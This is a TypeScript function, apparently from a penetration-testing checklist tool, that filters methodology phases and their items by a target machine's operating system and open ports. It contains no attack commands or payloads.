 * Filter and generate applicable phases & subcategories based on machine OS and detected open ports.
 * Items inside a universal subcategory that carry their own `serviceBranch` follow the same rule,
 * using that branch's default ports.
 */
export function generateApplicablePhases(machine: Machine, openPorts: number[] = []): MethodologyPhase[] {
  const portsSet = new Set(openPorts);
  const isLinux = machine.os === 'Linux' || machine.os === 'BSD' || machine.os === 'Android';
  const isWindows = machine.os === 'Windows';

  return MASTER_METHODOLOGY_FRAMEWORK.map((phase) => {
    const applicableSubcategories = phase.subcategories
      .filter((subcat) => branchApplies(subcat.serviceBranch, subcat.requiredPorts, isLinux, isWindows, portsSet))
      .map((subcat) => {
        const items = subcat.items.filter(
          (item) =>
            !item.serviceBranch ||
            branchApplies(
              item.serviceBranch,
              SERVICE_BRANCHES.find((b) => b.type === item.serviceBranch)?.defaultPorts,
              isLinux,
              isWindows,
              portsSet
            )
        );
        return items.length === subcat.items.length ? subcat : { ...subcat, items };
      });

    return {
      ...phase,
      subcategories: applicableSubcategories,
    };
  });
}
